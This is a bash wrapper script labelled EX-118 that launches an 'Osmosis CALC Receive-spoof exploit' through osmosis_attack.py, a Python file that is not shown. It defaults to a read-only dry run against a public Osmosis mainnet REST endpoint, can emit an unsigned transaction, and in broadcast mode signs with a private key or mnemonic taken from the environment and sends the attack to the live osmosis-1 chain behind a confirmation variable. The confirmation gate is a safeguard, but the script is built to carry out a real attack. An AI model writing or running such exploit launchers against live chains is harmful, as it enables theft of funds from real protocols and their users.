#!/usr/bin/env bash
# EX-118 guarded wrapper for the Osmosis CALC Receive-spoof exploit.
# Default is DRY-RUN / read-only: no key is required, no transaction is signed or sent.
# Broadcast requires --broadcast AND CONFIRM_BROADCAST=YES_BROADCAST_EX118.
set -euo pipefail
cd "$(dirname "$0")"

MODE="dry-run"
while [ $# -gt 0 ]; do
  case "$1" in
    --dry-run) MODE="dry-run" ;;
    --broadcast) MODE="broadcast" ;;
    --emit-unsigned) MODE="emit-unsigned" ;;
    --help|-h)
      cat <<'USAGE'
Usage: ./run.sh [--dry-run | --emit-unsigned | --broadcast]
Env:
  OSMOSIS_LCD_URL (recommended; e.g. https://osmosis-rest.publicnode.com; never put key-bearing URLs in files)
  OSMOSIS_PIN_HEIGHT (optional exact block pin for reproducible preflight; e.g. 78981330 on an archive LCD)
  OSMOSIS_SIM_SENDER (optional existing Osmosis account address for read-only dry-run simulation; no key needed)
  OSMOSIS_PRIVATE_KEY or OSMOSIS_MNEMONIC (only for --broadcast; NEVER store in a file)
  OSMOSIS_GAS_LIMIT (optional; default adaptive from simulation, >= 20M)
  OSMOSIS_GAS_PRICE_UOSMO_PER_GAS (optional; default 0.05 uosmo/gas)
  CONFIRM_BROADCAST=YES_BROADCAST_EX118 (required only for --broadcast)
USAGE
      exit 0 ;;
    *) echo "ABORT: unknown argument $1" >&2; exit 2 ;;
  esac
  shift
done

export OSMOSIS_LCD_URL="${OSMOSIS_LCD_URL:-https://osmosis-rest.publicnode.com}"
if [ "$MODE" = "dry-run" ]; then
  python3 osmosis_attack.py --dry-run
  exit $?
fi
if [ "$MODE" = "emit-unsigned" ]; then
  python3 osmosis_attack.py --emit-unsigned
  exit $?
fi

# ---- broadcast gate ----
if [ "${CONFIRM_BROADCAST:-}" != "YES_BROADCAST_EX118" ]; then
  echo "ABORT: broadcast requires CONFIRM_BROADCAST=YES_BROADCAST_EX118" >&2; exit 1
fi
if [ -z "${OSMOSIS_PRIVATE_KEY:-}" ] && [ -z "${OSMOSIS_MNEMONIC:-}" ]; then
  echo "ABORT: export OSMOSIS_PRIVATE_KEY or OSMOSIS_MNEMONIC locally for broadcast (never in a file)" >&2; exit 1
fi
echo "BROADCAST ENABLED: Osmosis chain osmosis-1; keys from env; LCD=$OSMOSIS_LCD_URL"
python3 osmosis_attack.py --broadcast
